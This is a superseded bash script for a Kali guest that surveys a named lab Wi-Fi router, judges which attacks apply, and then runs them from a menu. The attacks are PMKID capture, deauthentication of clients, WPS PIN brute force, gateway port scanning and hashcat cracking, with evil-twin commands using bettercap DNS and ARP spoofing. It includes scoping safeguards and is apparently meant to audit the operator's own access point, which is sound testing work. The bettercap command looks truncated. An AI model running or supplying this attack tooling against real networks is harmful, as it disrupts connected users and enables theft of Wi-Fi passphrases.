#!/usr/bin/env bash
# SUPERSEDED: use rust/wifi-audit (built on the guest as ~/wifi-audit/target/release/
# wifi-audit). Kept for reference only - it is NOT being patched further. Two copies of
# the same scoping logic is how this script ended up calling an undefined `warn` and
# reporting "refusing --out" for a bug that was not a refusal. The Rust version has the
# parser, the argv construction and the output gating as pure functions with 20 tests.
#
# wifi-audit-menu.sh - recon, feasibility verdict, then a menu of what actually applies.
#
# Run this INSIDE the Kali guest (it needs the radio). wifite2 automates attacks and
# airgeddon menus them, but neither tells you WHY something is off-limits. This does:
# it reads what the AP actually advertises, prints a verdict per attack class with the
# reason, and only then offers the ones that are viable.
#
# Usage:
#   sudo ./wifi-audit-menu.sh --ssid LAB_WIFI_ROUTER_2.4
#   sudo ./wifi-audit-menu.sh --bssid 02:00:5E:10:00:A1 --chan 1 --seconds 40
#   ./wifi-audit-menu.sh --parse-csv survey-01.csv --ssid LAB_WIFI_ROUTER_2.4   # offline, no radio
#
# Options:
#   --ssid ESSid      target by name (EXACT column-14 match; ambiguous matches abort)
#   --bssid MAC       target by MAC - preferred, it cannot be ambiguous
#   --chan N          2.4 GHz channel to lock (default 1)
#   --iface NAME      monitor interface to use/create (default: auto)
#   --seconds N       survey window (default 35)
#   --out DIR         where scoped hashes go (default ~/captures); vetted, owner-only
#   --keep-raw        also retain the CHANNEL-WIDE pcap (contains neighbours' frames)
#   --no-scan         skip recon, reuse the last survey (needs a prior run)
#   --auto N          run option N immediately and exit (for scripting)
#   --parse-csv FILE  offline mode: resolve the target from a saved airodump CSV, print
#                     the verdict, and exit. No radio, no root needed. Used by the tests.
#
# Safety:
#   - refuses every active attack until the target is pinned to exactly one BSSID
#   - hashes are filtered to the pinned BSSID (field 4 of a 22000 line) before saving
#   - raw captures stay in the 0700 temp dir unless --keep-raw is given
#   - deauth is offered UNICAST first; broadcast drops all clients including this Mac
#   - file creation goes through the sibling script's hardened save_out/check_outdir
#     (canonicalized OUTDIR, entropy-suffixed names, O_EXCL, chown -h), so this script
#     has exactly one implementation of that logic, not two drifting apart
#   - cracking runs on the host GPU: the guest has no OpenCL device
set -u
umask 077

SSID=""; BSSID=""; CHAN=1; SECS=35; OUTDIR="$HOME/captures"; IFACE=""; MON=""
NO_SCAN=0; AUTO=""; MON_MADE_BY_US=0; RESUME_CSV=""; KEEP_RAW=0; NM_WAS=0; PARSE_CSV=""
while [ $# -gt 0 ]; do
  case "$1" in
    --ssid)      SSID="${2:-}"; shift 2 ;;
    --bssid)     BSSID="${2:-}"; shift 2 ;;
    --chan)      CHAN="${2:-1}"; shift 2 ;;
    --iface)     IFACE="${2:-}"; shift 2 ;;
    --seconds)   SECS="${2:-35}"; shift 2 ;;
    --out)       OUTDIR="${2:-}"; shift 2 ;;
    --keep-raw)  KEEP_RAW=1; shift ;;
    --no-scan)   NO_SCAN=1; shift ;;
    --auto)      AUTO="${2:-}"; shift 2 ;;
    --parse-csv) PARSE_CSV="${2:-}"; shift 2 ;;
    -h|--help)   awk 'NR>1 && /^set -u/{exit} {print}' "$0"; exit 0 ;;
    *) echo "unknown arg: $1" >&2; exit 2 ;;
  esac
done

SELF_DIR="$(cd -- "$(dirname "$0")" 2>/dev/null && pwd -P)"
HELPERS="$SELF_DIR/kali-wifi-passthrough-check.sh"
[ -f "$HELPERS" ] || { echo "needs its sibling script: $HELPERS" >&2; exit 1; }
# One implementation of hardened output handling, shared with the check script and
# with bin/test-save-out.sh. If the banners move, this fails loudly instead of silently.
eval "$(awk '/>>> out-helpers/,/<<< out-helpers/' "$HELPERS")" || exit 1

say()  { printf '%s\n' "$*"; }
dim()  { printf '       %s\n' "$*"; }
hdr()  { printf '\n\033[1m%s\033[0m\n' "$*"; }
# The eval'd out-helpers call warn/note/ok/bad. They lived only in the check script, so
# in this menu check_outdir died on "warn: command not found" (exit 127) and its failure
# was indistinguishable from a genuine refusal - which is part of why this is being
# rewritten in Rust with one implementation instead of two drifting copies.
warn() { printf '[WARN] %s\n' "$*"; }
note() { printf '       %s\n' "$*"; }
ok()   { printf '[PASS] %s\n' "$*"; }
bad()  { printf '[FAIL] %s\n' "$*"; }

# ---------------------------------------------------------------- target resolution
# Reads an airodump CSV (with the AP/STA section tags this script adds) and prints the
# BSSID(s) whose ESSID COLUMN equals the requested name exactly. Column 14, one leading
# space and trailing fill stripped; no substring matching anywhere, because a neighbour
# echoing your SSID prefix must never become your target.
# The ESSID is NOT a comma-safe column: SSIDs may contain commas, and airodump does not
# quote the field. So a hostile AP named  "LAB_WIFI_ROUTER_2.4,evil"  would put exactly
# "LAB_WIFI_ROUTER_2.4" in the field this parser reads, and get pinned as YOUR target.
# Reconstruct instead: re-join every field between the ESSID column and the trailing
# Key column, strip airodump's single padding space, then take exactly ID-length bytes.
# Trailing spaces inside ID-length are meaningful and are preserved.
resolve_from_rows() {
  awk -v want="$1" '
    BEGIN { FS = "," }
    $1 == "AP" {
      line = $0; sub(/^AP,/, "", line)
      n = split(line, f, ",")
      if (n < 14) next
      idlen = f[13] + 0
      if (idlen < 1 || idlen > 32) next          # disagreeing ID-length: reject the row
      ess = f[14]
      if (n > 15) { for (i = 15; i <= n - 1; i++) ess = ess "," f[i] }
      sub(/^ /, "", ess)
      ess = substr(ess, 1, idlen)
      if (ess == want) print f[1]
    }' "$2" | sort -u
}
# same reconstruction, for display
essid_of_row() {
  awk '
    BEGIN { FS = "," }
    $1 == "AP" {
      line = $0; sub(/^AP,/, "", line)
      n = split(line, f, ",")
      if (n < 14) next
      idlen = f[13] + 0
      if (idlen < 1 || idlen > 32) next
      ess = f[14]
      if (n > 15) { for (i = 15; i <= n - 1; i++) ess = ess "," f[i] }
      sub(/^ /, "", ess)
      if (tolower(f[1]) == tolower(m)) { print substr(ess, 1, idlen); exit }
    }' m="$1" "$2"
}
# rows are tagged "AP,"/"STA," by the section parser, so the ESSID column shifts by one
build_rows() {
  awk -F, '
    BEGIN { sec="none" }
    /^BSSID,/            { sec="ap";  next }
    /^Station MAC,/      { sec="sta"; next }
    /^[[:space:]]*$/     { next }
    sec=="ap"  { print "AP," $0 }
    sec=="sta" { print "STA," $0 }
  ' "$1"
}
sta_of() {
  awk -F, -v b="$1" '$1=="STA" { r=$0; sub(/^STA,/, "", r)
    if (index(tolower(r), tolower(b)) > 0) print $2 }' "$WORK/rows" | sort -u
}

# Validate --bssid shape HERE, before the offline early-exit and before anything
# reaches a grep or an attack: a malformed MAC must never become a pattern or a target.
if [ -n "$BSSID" ]; then
  BSSID="$(printf '%s' "$BSSID" | tr 'A-F' 'a-f')"
  case "$BSSID" in
    ????????????) BSSID="$(printf '%s' "$BSSID" | sed 's/\(..\)/\1:/g; s/:$//')" ;;
  esac
  printf '%s' "$BSSID" | grep -qE '^([0-9a-f]{2}:){5}[0-9a-f]{2}$' \
    || { echo "--bssid must be aa:bb:cc:dd:ee:ff or aabbccddeeff, got '$BSSID'" >&2; exit 2; }
fi

if [ -n "$PARSE_CSV" ]; then
  [ -f "$PARSE_CSV" ] || { echo "no such csv: $PARSE_CSV" >&2; exit 2; }
  WORK="$(mktemp -d)"; trap 'rm -rf "$WORK"' EXIT
  build_rows "$PARSE_CSV" > "$WORK/rows"
  if [ -n "$BSSID" ]; then say "pinned: $BSSID"; exit 0; fi
  [ -n "$SSID" ] || { echo "give --ssid or --bssid" >&2; exit 2; }
  M="$(resolve_from_rows "$SSID" "$WORK/rows")"
  N="$(printf '%s\n' "$M" | grep -c ':')"
  case "$N" in
    1) say "RESOLVED $SSID -> $(printf '%s\n' "$M" | head -1)"; exit 0 ;;
    0) say "NO EXACT MATCH for '$SSID'"; exit 1 ;;
    *) say "AMBIGUOUS: $N BSSIDs advertise '$SSID'"; printf '%s\n' "$M" | sed 's/^/  /'; exit 1 ;;
  esac
fi

[ "$(id -u)" = 0 ] || { echo "run as root (needs monitor mode + injection)" >&2; exit 1; }
need() { command -v "$1" >/dev/null || { echo "missing: $1 (apt install $2)" >&2; exit 1; }; }
need airodump-ng aircrack-ng; need hcxdumptool hcxdumptool
need hcxpcapngtool hcxtools; need aireplay-ng aircrack-ng

mkdir -p "$OUTDIR" 2>/dev/null || { echo "cannot create --out '$OUTDIR'" >&2; exit 1; }
if ! check_outdir "$OUTDIR"; then echo "refusing --out '$OUTDIR'" >&2; exit 1; fi
OUTDIR="$OUTDIR_RESOLVED"

WORK="$(mktemp -d)"; CSV="$WORK/survey-01.csv"
cleanup() {
  [ "$MON_MADE_BY_US" = 1 ] && [ -n "$MON" ] && iw dev "$MON" del >/dev/null 2>&1
  # airmon-ng check kill stops NetworkManager; a VM's DHCP lease then expires with
  # nothing left to renew it and the guest goes dark mid-audit. Put it back.
  if [ "$NM_WAS" = 1 ]; then
    systemctl start NetworkManager >/dev/null 2>&1
    dhclient -1 -q "$(ip route 2>/dev/null | awk '/default/{print $5; exit}')" >/dev/null 2>&1
  fi
  rm -rf "$WORK"
}
trap cleanup EXIT

# ---------------------------------------------------------------- 1. monitor iface
hdr "1. radio"
pgrep -x NetworkManager >/dev/null 2>&1 && NM_WAS=1
airmon-ng check kill >/dev/null 2>&1
MON="$(iw dev | awk '/Interface /{print $2}' | grep -E 'mon' | head -1)"
if [ -z "$MON" ] && [ -n "$IFACE" ]; then MON="$IFACE"; fi
if [ -z "$MON" ]; then
  BASE="$(iw dev | awk '/Interface /{print $2; exit}')"
  [ -n "$BASE" ] || { echo "no wireless interface - is the USB device attached to the VM?" >&2; exit 1; }
  airmon-ng start "$BASE" >/dev/null 2>&1
  MON="$(iw dev | awk '/Interface /{print $2}' | grep -E 'mon' | head -1)"
  [ -n "$MON" ] || { MON="mon0"; iw dev "$BASE" interface add "$MON" type monitor >/dev/null 2>&1 && MON_MADE_BY_US=1; }
fi
[ -n "$MON" ] && iw dev "$MON" info >/dev/null 2>&1 || { echo "could not get a monitor interface" >&2; exit 1; }
ip link set "$MON" up >/dev/null 2>&1
iw dev "$MON" set freq $(( 2407 + 5 * CHAN )) >/dev/null 2>&1
say "monitor iface: $MON   locked to 2.4 GHz ch $CHAN"
iw reg get 2>/dev/null | head -2 | sed 's/^/       /'

# ---------------------------------------------------------------- 2. survey
if [ "$NO_SCAN" = 1 ] && [ -n "$RESUME_CSV" ] && [ -f "$RESUME_CSV" ]; then
  CSV="$RESUME_CSV"; hdr "2. reusing previous survey: $CSV"
else
  hdr "2. passive survey (${SECS}s, no frames transmitted)"
  # NOT `timeout N airodump-ng`: SIGTERM leaves a defunct child and the parent runs on.
  # SIGINT is airodump's own shutdown path and the only one that flushes the CSV.
  airodump-ng --output-format csv -w "$WORK/survey" --band bg "$MON" >/dev/null 2>&1 &
  AD=$!; i=0
  while [ "$i" -lt "$SECS" ]; do kill -0 "$AD" 2>/dev/null || break; sleep 1; i=$((i+1)); done
  kill -INT "$AD" 2>/dev/null; sleep 2
  kill -0 "$AD" 2>/dev/null && kill -KILL "$AD" 2>/dev/null
  wait "$AD" 2>/dev/null
  [ -f "$CSV" ] || { echo "airodump produced no CSV" >&2; exit 1; }
fi
build_rows "$CSV" > "$WORK/rows"

# ---------------------------------------------------------------- 3. pin the target
hdr "3. target"
CAND=""
if [ -n "$BSSID" ]; then
  # exact column comparison, not a regex over the row: a MAC containing regex
  # metacharacters must never become a pattern
  CAND="$(awk -F, -v b="$BSSID" '$1=="AP" && tolower($2)==b {print $2; exit}' "$WORK/rows")"
  if [ -z "$CAND" ]; then
    CAND="$BSSID"
    warn "pinned BSSID not seen in this survey; proceeding on your word"
  else
    say "pinned by --bssid: $CAND"
  fi
elif [ -n "$SSID" ]; then
  CAND="$(resolve_from_rows "$SSID" "$WORK/rows")"
  NC="$(printf '%s\n' "$CAND" | grep -c ':')"
  case "$NC" in
    1) CAND="$(printf '%s\n' "$CAND" | head -1)"; say "resolved '$SSID' -> $CAND" ;;
    0) echo "
No AP with ESSID exactly '$SSID' in this survey. Names seen:"
       awk 'BEGIN{FS=","} $1=="AP"{ line=$0; sub(/^AP,/,"",line); n=split(line,f,",")
             if(n<14) next; id=f[13]+0; if(id<1||id>32) next; e=f[14]
             if(n>15){for(i=15;i<=n-1;i++) e=e","f[i]}
             sub(/^ /,"",e); print "  " f[1] "  [" substr(e,1,id) "]" }' "$WORK/rows"
       exit 1 ;;
    *) echo "
'$SSID' matched $NC BSSIDs - refusing to guess which one is yours:"
       printf '%s\n' "$CAND" | sed 's/^/  /'
       echo "Re-run with --bssid <MAC>."
       exit 1 ;;
  esac
else
  echo "give me --ssid or --bssid" >&2; exit 2
fi
TARGET_ROW="$(awk -F, -v b="$CAND" '$1=="AP" && tolower($2)==tolower(b) {print; exit}' "$WORK/rows" | sed 's/^AP,//')"
PRIV="$(printf '%s' "$TARGET_ROW" | tr ',' '\n' | sed 's/^ *//;s/ *$//' | grep -m1 -E '^(WPA2|WPA3|WPA|OPN|WEPA|OPEN)$')"
CIPH="$(printf '%s' "$TARGET_ROW" | tr ',' '\n' | sed 's/^ *//;s/ *$//' | grep -m1 -E '^(CCMP|TKIP|WRD|WEP104|NONE)$')"
AKM="$(printf '%s'  "$TARGET_ROW" | tr ',' '\n' | sed 's/^ *//;s/ *$//' | grep -m1 -E '^(PSK|SAE|EAP|none|MGT)$')"
SIGL="$(printf '%s' "$TARGET_ROW" | tr ',' '\n' | sed 's/^ *//;s/ *$//' | grep -m1 -E '^-?[0-9]{2}$')"
CLIENTS="$(sta_of "$CAND" | grep -c ':')"; CLIENTS="${CLIENTS:-0}"
ESSID_SHOWN="$(essid_of_row "$CAND" "$WORK/rows")"
say "ESSID     : ${ESSID_SHOWN:-?}"
say "security  : ${PRIV:-?} / ${CIPH:-?} / ${AKM:-?}    signal: ${SIGL:-?} dBm    clients seen: $CLIENTS"

# ---------------------------------------------------------------- 4. WPS + PMF
hdr "4. advertised capabilities"
WPS="no"; WOUT=""
if command -v wash >/dev/null; then
  # anchor on the BSSID COLUMN, not a substring grep of the whole line
  WOUT="$(timeout 30 wash -i "$MON" -a -2 -n 3 2>/dev/null | awk -v b="$CAND" 'tolower($1)==tolower(b)' | head -2)"
  printf '%s' "$WOUT" | grep -qiE 'Yes|v[12]\.0' && WPS="yes"
  say "WPS       : $WPS"
  [ -n "$WOUT" ] && dim "$WOUT"
else
  say "WPS       : unknown (apt install reaver, which provides wash)"
fi

# PMF from the TARGET's own beacons/probe responses only. A neighbour's RSN capability
# must never decide whether deauth is viable against your AP.
MFPC="unknown"; MFPR="unknown"; RSN=""
if command -v tshark >/dev/null; then
  RSN="$(timeout 20 tshark -i "$MON" \
        -Y "wlan.bssid == $CAND && (wlan.fc.type_subtype==8 || wlan.fc.type_subtype==5)" \
        -T fields -e wlan.rsn.capabilities 2>/dev/null | head -1 | cut -d, -f1)"
  if printf '%s' "$RSN" | grep -qE '^0x[0-9a-fA-F]+$'; then
    v=$((16#${RSN#0x}))
    [ $(( v & 0x40 )) -ne 0 ] && MFPC="yes" || MFPC="no"
    [ $(( v & 0x80 )) -ne 0 ] && MFPR="yes" || MFPR="no"
  fi
else
  say "PMF       : not parsed - apt install tshark  (bit 6 = capable, bit 7 = required)"
fi
[ "$MFPC" != "unknown" ] && say "PMF       : capable=$MFPC required=$MFPR (RSN cap $RSN of $CAND)"

# ---------------------------------------------------------------- 5. verdict
hdr "5. what is actually possible here"
V_DEAUTH="yes"; R_DEAUTH=""
if [ "$MFPR" = "yes" ]; then V_DEAUTH="no"; R_DEAUTH="PMF is REQUIRED - unauthenticated deauth frames will be dropped"; fi
[ "$MFPR" = "unknown" ] && R_DEAUTH="PMF status unverified; WPA2-PSK APs usually leave it optional"
[ -n "$R_DEAUTH" ] || R_DEAUTH="no PMF requirement observed"

V_PMKID="yes"; R_PMKID=""
case "$AKM$PRIV" in
  *SAE*) V_PMKID="no"; R_PMKID="SAE/WPA3 in use - no PMKID is carried in EAPOL M1" ;;
  *)     R_PMKID="WPA2-PSK: PMKID may be offered; hcxdumptool also yields M12E2 pairs either way" ;;
esac

V_CRACK="yes"; R_CRACK="offline dictionary against captured digests"
V_WPS="no"; R_WPS="AP does not advertise WPS - PIN brute and Pixie Dust are both unavailable"
[ "$WPS" = "yes" ] && { V_WPS="yes"; R_WPS="WPS advertised - PIN brute applies; check lockout behaviour first"; }
V_LAN="yes"; R_LAN="gateway is reachable through the guest's NAT uplink"
V_TWIN="yes"; R_TWIN="always constructible; it will steal this Mac's own association"

p3() { printf '  %-3s %-34s %-10s %s\n' "$1" "$2" "$3" "$4"; }
printf '\n'; printf '  %-3s %-34s %-10s %s\n' "" "ATTACK CLASS" "VERDICT" "WHY"
printf '  %-3s %-34s %-10s %s\n' "" "----------------------------------" "--------" "----"
p3 1 "PMKID capture (no deauth)"     "$V_PMKID" "$R_PMKID"
p3 2 "Handshake via unicast deauth"  "$V_DEAUTH" "$R_DEAUTH"
p3 3 "Offline dictionary crack"      "$V_CRACK" "$R_CRACK"
p3 4 "WPS PIN / Pixie Dust"          "$V_WPS" "$R_WPS"
p3 5 "Gateway surface (admin/UPnP)"  "$V_LAN" "$R_LAN"
p3 6 "Evil twin / captive portal"    "$V_TWIN" "$R_TWIN"
printf '\n'
dim "excluded by what the AP advertises, not by tool availability."

# ---------------------------------------------------------------- actions
# Every capture lands in $WORK first; only the BSSID-scoped hash is saved to --out.
scope_hashes() {   # $1 = all-hashes file, $2 = destination
  local macn; macn="$(printf '%s' "$CAND" | tr -d ':-' | tr 'A-F' 'a-f')"
  awk -F'*' -v m="$macn" '$4 == m' "$1" > "$2" 2>/dev/null
}

run_pmkid() {
  say "hcxdumptool 75 s on ch $CHAN - transmits association requests, no deauth."
  local o="$OUTDIR/pmkid-$(date -u +%Y%m%dT%H%M%SZ)"
  timeout 75 hcxdumptool -i "$MON" -c "${CHAN}a" -w "$WORK/raw.pcapng" --rds=2 -t 4 >"$WORK/hcx.log" 2>&1
  hcxpcapngtool -o "$WORK/all.22000" "$WORK/raw.pcapng" >/dev/null 2>&1
  scope_hashes "$WORK/all.22000" "$WORK/target.22000"
  local kept all
  kept="$(grep -c '^WPA' "$WORK/target.22000" 2>/dev/null)"; kept="${kept:-0}"
  all="$(grep -c '^WPA' "$WORK/all.22000" 2>/dev/null)"; all="${all:-0}"
  say "digests for the pinned target: $kept (of $all captured; $((all-kept)) discarded as other BSSIDs)"
  if [ "$KEEP_RAW" = 1 ]; then
    warn "--keep-raw: saving the CHANNEL-WIDE pcap (contains neighbours' frames)"
    save_out "$WORK/raw.pcapng" pmkid-channel pcapng
  else
    note "raw channel-wide pcap stays in the temp dir, deleted on exit"
  fi
  save_out "$WORK/target.22000" hash 22000
  [ "$kept" -gt 0 ] && grep -o 'WPA\*0[12]' "$WORK/target.22000" | sort | uniq -c | sed 's/^/       /'
}

run_deauth() {
  say "Clients observed for $CAND:"
  sta_of "$CAND" | head -8 | sed 's/^/       /'
  printf 'Unicast target client MAC (blank = BROADCAST, which drops every client INCLUDING THIS MAC): '
  read -r CL
  if [ -n "$CL" ]; then
    say "aireplay-ng -0 4 -a $CAND -c $CL $MON   (4 deauths to one station, then reconnect is captured)"
    timeout 60 aireplay-ng -0 4 -a "$CAND" -c "$CL" "$MON" 2>&1 | tail -4 | sed 's/^/       /'
  else
    printf 'BROADCAST deauth affects your own connection and every device. Type YES to proceed: '
    read -r A; [ "$A" = "YES" ] || { say "aborted"; return; }
    timeout 45 aireplay-ng -0 8 -a "$CAND" "$MON" 2>&1 | tail -4 | sed 's/^/       /'
  fi
  say "now capture the reconnect passively:"
  local o="$OUTDIR/handshake-$(date -u +%Y%m%dT%H%M%SZ)"
  timeout 60 hcxdumptool -i "$MON" -c "${CHAN}a" -w "$WORK/raw2.pcapng" --rds=1 -t 3 >"$WORK/hcx2.log" 2>&1
  hcxpcapngtool -o "$WORK/all2.22000" "$WORK/raw2.pcapng" >/dev/null 2>&1
  scope_hashes "$WORK/all2.22000" "$WORK/target2.22000"
  if [ "$KEEP_RAW" = 1 ]; then
    warn "--keep-raw: saving the CHANNEL-WIDE pcap (contains neighbours' frames)"
    save_out "$WORK/raw2.pcapng" handshake-channel pcapng
  else
    note "raw channel-wide pcap stays in the temp dir, deleted on exit"
  fi
  save_out "$WORK/target2.22000" hash 22000
  dim "scoped hash saved for $CAND"
}

run_crack() {
  say "No GPU exists inside this guest - hashcat here would run on emulated CPU."
  say "Crack on the macOS host instead. From the Mac:"
  dim "scp -r kali@$(ip -4 addr show eth0 2>/dev/null | awk '/inet /{print $2}' | cut -d/ -f1):$OUTDIR/*.22000 ~/devel/cybertoolkit/lab/wifi-pentest/captures/"
  dim "cd ~/devel/cybertoolkit/lab/wifi-pentest"
  dim "hashcat -m 22000 -a 0 captures/<file>.22000 wordlists/rockyou.txt"
  say "Measured on this M5: 90,592 H/s. rockyou=14.3M keys -> ~2 min. best64 rules -> ~3 h."
  say "rockyou already ran against the earlier digests and found nothing: the PSK is not a dictionary word."
}

run_wps() {
  if [ "$V_WPS" != "yes" ]; then say "Not applicable: $R_WPS"; return; fi
  say "bully -b $CAND -S $MON   (starts with the 0x000000 checksum trick, then sequential)"
  printf 'WPS PIN brute can lock the AP out. Proceed? [y/N] '; read -r A
  [ "$A" = "y" ] || { say "aborted"; return; }
  timeout 300 bully -b "$CAND" -S "$MON" 2>&1 | tail -12 | sed 's/^/       /'
}

run_lan() {
  GW="$(ip route 2>/dev/null | awk '/default/{print $3; exit}')"
  say "Gateway from the guest's view: ${GW:-unknown} (NAT - the router sees this traffic as the Mac)"
  nmap -Pn -sT -p 21,22,23,53,80,443,445,1900,7547,8080,8443 --open "${GW:-192.168.1.1}" 2>&1 | grep -E "^[0-9]+/|Nmap done" | sed 's/^/       /'
  say "admin page fingerprint:"
  curl -s -m 6 -D - -o "$WORK/admin.html" "http://${GW:-192.168.1.1}/" 2>/dev/null | grep -iE "^HTTP|^server|^www-authenticate" | sed 's/^/       /'
  [ -s "$WORK/admin.html" ] && grep -oiE 'src="[^"]*"|<title>[^<]*</title>' "$WORK/admin.html" | head -4 | sed 's/^/       /'
  say "TLS cert of the admin panel (vendor/model):"
  echo | openssl s_client -connect "${GW:-192.168.1.1}:443" 2>/dev/null | openssl x509 -noout -subject -issuer 2>/dev/null | sed 's/^/       /'
}

run_twin() {
  say "Evil twin will make this Mac roam onto a network YOU control; the guest's uplink dies with it."
  say "Prereq: apt install bettercap hostapd wireless-tools, and a second radio (this one is in monitor mode)."
  printf 'This needs a second interface. Type YES to see the command anyway: '; read -r A
  [ "$A" = "YES" ] || { say "aborted"; return; }
  dim "bettercap -eval 'wifi.on; ap.scan; http.proxy.on; dns.spoof.on; arp.spoof.on; wifi.evilste'"
  dim "or: airgeddon (menu-driven, handles the channel/PSK dance for you)"
}

# ---------------------------------------------------------------- menu
choice="${AUTO:-}"
if [ -z "$choice" ]; then
  hdr "6. choose"
  printf '  1) PMKID capture            2) handshake via unicast deauth\n'
  printf '  3) offline crack (on host)  4) WPS PIN brute\n'
  printf '  5) gateway surface scan     6) evil twin (needs 2nd radio)\n'
  printf '  r) re-survey                q) quit\n\n'
  printf 'attack> '
  while read -r choice; do
    case "$choice" in
      1) run_pmkid ;; 2) run_deauth ;; 3) run_crack ;; 4) run_wps ;;
      5) run_lan ;;   6) run_twin ;;
      r|R) NO_SCAN=0; say "re-survey: re-run the script"; exit 0 ;;
      q|Q|'') break ;;
      *) say "1-6, r, or q" ;;
    esac
    printf '\nattack> '
  done
else
  case "$choice" in 1) run_pmkid ;; 2) run_deauth ;; 3) run_crack ;; 4) run_wps ;; 5) run_lan ;; 6) run_twin ;; *) echo "bad --auto" >&2; exit 2 ;; esac
fi

hdr "artifacts"
ls -l "$OUTDIR" 2>/dev/null | tail -6 | sed 's/^/  /'
say "A .22000 file is crackable offline forever. Delete these when you are done."
say "Rotating the PSK does invalidate any earlier capture."
